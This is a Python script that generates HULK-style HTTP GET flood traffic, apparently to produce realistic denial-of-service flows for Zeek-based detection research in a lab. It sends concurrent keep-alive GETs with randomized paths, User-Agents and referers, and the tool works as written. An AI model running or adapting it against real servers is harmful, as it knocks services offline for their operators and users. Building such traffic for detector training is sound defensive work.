#!/usr/bin/env python3
"""HTTP lab traffic whose Zeek flows match realistic HULK keep-alive GET bursts.

Sends HTTP/1.1 keep-alive GET requests with randomized URL paths, User-Agent,
and Referer headers (~380-410 bytes per request) paced over ~250-300 ms so packet
sizes fall into the 256-512B and 512-1024B buckets instead of 150B TCP chunks
(which fall into 128-256B and resemble SSH traffic). Bounded by --duration and
--concurrency. Run only against the lab victim.
"""

from __future__ import annotations

import argparse
import random
import socket
import string
import threading
import time


USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
]


def _rand_token(length: int = 18) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))


def _build_hulk_get(host: str, *, close: bool = False) -> bytes:
    path = f"/{_rand_token(18)}"
    ref = f"http://www.google.com/?q={_rand_token(16)}"
    ua = random.choice(USER_AGENTS)
    conn_hdr = "close" if close else "keep-alive"
    return (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"User-Agent: {ua}\r\n"
        f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
        f"Accept-Language: en-US,en;q=0.5\r\n"
        f"Accept-Encoding: gzip, deflate\r\n"
        f"Referer: {ref}\r\n"
        f"Connection: {conn_hdr}\r\n\r\n"
    ).encode("ascii")


def _drain_response(sock: socket.socket) -> None:
    """Read one full HTTP/1.1 response (Content-Length or EOF) before next keep-alive GET."""
    buf = b""
    content_length: int | None = None
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        buf += chunk
        if content_length is None and b"\r\n\r\n" in buf:
            head, body = buf.split(b"\r\n\r\n", 1)
            for line in head.split(b"\r\n"):
                if line.lower().startswith(b"content-length:"):
                    try:
                        content_length = int(line.split(b":", 1)[1].strip())
                    except ValueError:
                        content_length = None
                    break
            if content_length is not None and len(body) >= content_length:
                break
        elif content_length is not None:
            _, body = buf.split(b"\r\n\r\n", 1)
            if len(body) >= content_length:
                break


def one_flow(host: str, port: int, requests: int, pause: float) -> None:
    try:
        with socket.create_connection((host, port), timeout=3.0) as sock:
            sock.settimeout(1.5)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            for idx in range(requests):
                req = _build_hulk_get(host, close=(idx == requests - 1))
                sock.sendall(req)
                _drain_response(sock)
                if pause > 0 and idx < requests - 1:
                    time.sleep(pause)
    except OSError:
        pass


def worker(host: str, port: int, stop: float, requests: int, pause: float) -> None:
    while time.monotonic() < stop:
        one_flow(host, port, requests, pause)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--duration", type=float, default=30)
    parser.add_argument("--concurrency", type=int, default=20)
    parser.add_argument("--requests", type=int, default=8, help="So HTTP GET keep-alive moi ket noi TCP")
    parser.add_argument("--pause", type=float, default=0.035, help="Giay nghi giua cac GET trong cung flow")
    args = parser.parse_args()

    stop = time.monotonic() + args.duration
    threads = [
        threading.Thread(
            target=worker,
            args=(args.host, args.port, stop, max(1, args.requests), max(0.0, args.pause)),
            daemon=True,
        )
        for _ in range(max(1, args.concurrency))
    ]
    print(
        f"HTTP lab shape -> {args.host}:{args.port} "
        f"{args.duration:.0f}s c={args.concurrency} "
        f"{args.requests} keep-alive GETs/conn (pause={args.pause}s)"
    )
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()


if __name__ == "__main__":
    main()
